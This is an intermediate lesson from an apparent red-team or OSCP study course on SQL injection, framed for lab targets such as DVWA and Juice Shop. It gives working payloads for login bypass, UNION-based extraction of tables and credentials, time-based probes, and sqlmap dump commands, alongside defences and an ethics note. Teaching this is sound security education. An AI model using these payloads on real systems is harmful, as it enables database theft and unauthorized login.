---
title: SQL Injection (Manual + sqlmap)
status: draft
level: intermediate
time: 120 min
created: 2026-12-20
prerequisites: [02-web-attacks/01-http-and-burp]
tools: [burpsuite, sqlmap, curl]
lab-safe: yes
---

# Lesson 02.03 — SQL Injection (Manual + sqlmap)

> After this lesson you can detect SQL injection, extract data with a manual UNION query, exploit a login bypass, and know when (and how) to reach for sqlmap.

## 1. Concept

**SQL injection (SQLi)** happens when user input is concatenated straight into a SQL query. By injecting SQL syntax you change what the query does — read other tables, bypass logins, sometimes run commands.

Analogy: the app meant to ask "find the user named `X`" but you supply an `X` that rewrites the whole question into "find the user named anything, and also dump every password."

New terms (→ `GLOSSARY.md`): **in-band/UNION**, **boolean/time-based blind**, **column count**, **information_schema**.

## 2. Why it matters

- **Defender's view:** SQLi is prevented by parameterized queries/prepared statements; detections watch for `'`, `UNION`, `--`, `SLEEP(` in parameters. Still a top-tier real-world breach cause.
- **Attacker's view:** a single injectable parameter can dump the entire database (including password hashes) or bypass authentication outright.

## 3. Essential commands / payloads

| Thing | What it does |
|---------|--------------|
| `'` | Break the query — error = possible SQLi |
| `' OR '1'='1' -- -` | Classic login/boolean bypass |
| `' ORDER BY 3 -- -` | Find column count (increment until it errors) |
| `' UNION SELECT 1,2,3 -- -` | Find which columns display |
| `UNION SELECT user(),@@version,3` | Leak DB user/version |
| `UNION SELECT table_name,2,3 FROM information_schema.tables` | List tables |
| `sqlmap -u 'URL?id=1' --batch` | Automated detection/exploitation |
| `sqlmap -r req.txt --dbs --dump` | Use a saved Burp request; dump DBs |

## 4. Demonstration

**Detect.** Append a quote to a parameter (via Burp Repeater):

```text
GET /item.php?id=1'  →  500 error / SQL syntax message  → injectable
```

**Find columns, then data (UNION):**

```text
?id=1' ORDER BY 4 -- -        → error at 4, so 3 columns
?id=1' UNION SELECT 1,2,3 -- - → page prints "2" and "3" (reflected cols)
?id=1' UNION SELECT 1,table_name,3 FROM information_schema.tables -- -
?id=1' UNION SELECT 1,concat(user,0x3a,password),3 FROM users -- -
```

```text
admin:5f4dcc3b5aa765d61d8327deb882cf99
```

That hash (`password`) then goes to the password-cracking track (Lesson 04.02).

**Login bypass:** in a username field, `admin' -- -` comments out the password check; `' OR 1=1 -- -` logs in as the first user.

**When manual is painful, sqlmap:** save the request from Burp to `req.txt`, then

```bash
sqlmap -r req.txt --batch --dbs
sqlmap -r req.txt --batch -D appdb -T users --dump
```

What to notice: learn the manual UNION *first* — the OSCP exam limits automated tools, and sqlmap only shines once you understand what it's doing.

## 5. Hands-on practice

Target: *DVWA (SQLi module) or Juice Shop on your lab.*

1. Find an injectable parameter with `'`.
2. Determine the column count with `ORDER BY`.
3. Identify displayed columns with `UNION SELECT 1,2,3,...`.
4. Dump the DB version, then table names, then a credentials table.
5. Perform a login bypass on a login form.
6. Repeat the data extraction with `sqlmap -r req.txt` and compare.

## 6. Verification

- [ ] I confirmed injection with an error or behavioural change.
- [ ] I extracted real data via a manual UNION query.
- [ ] I bypassed a login manually.
- [ ] I reproduced a dump with sqlmap from a saved request.

## 7. Check yourself

1. What root cause makes SQLi possible, and what fixes it?
2. Why do you run `ORDER BY N` before a UNION attack?
3. What's the difference between in-band (UNION) and blind SQLi?
4. Why learn manual SQLi before sqlmap for the OSCP?

(Answers at the bottom.)

## 8. Ethics and safety note

Dumping a database is high-impact. UNION/`DROP`/stacked queries can corrupt data — never test against anything but lab apps or an authorized scope, and avoid destructive payloads. sqlmap's `--os-shell`/`--dump` are powerful; use only where permitted. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the vulnerable request, the working payloads, and extracted (lab) data to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add web 02.03 (sql injection)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| No error on `'` | Blind or integer context | Try boolean (`' AND 1=1`/`1=2`) or time-based (`SLEEP(5)`) |
| UNION columns mismatch | Wrong count or types | Fix `ORDER BY` count; use `NULL`s for type mismatches |
| Comment not working | Wrong comment style | Try `-- -`, `#`, or `/* */` per DB engine |
| sqlmap says "not injectable" | Needs the exact request | Use `-r req.txt`, set `--level`/`--risk`, specify `-p param` |

## Further reading

- PortSwigger SQL injection labs; HackTricks SQLi cheat sheet; PayloadsAllTheThings SQLi.

## Answers

1. Untrusted input concatenated into a SQL string; parameterized queries / prepared statements fix it.
2. To discover how many columns the query returns, which a UNION SELECT must match exactly.
3. In-band returns data directly in the response (UNION/errors); blind infers data from true/false behaviour or time delays with no direct output.
4. The exam restricts automated exploitation tools, and you must understand the query to fix sqlmap when it fails — which it often does.
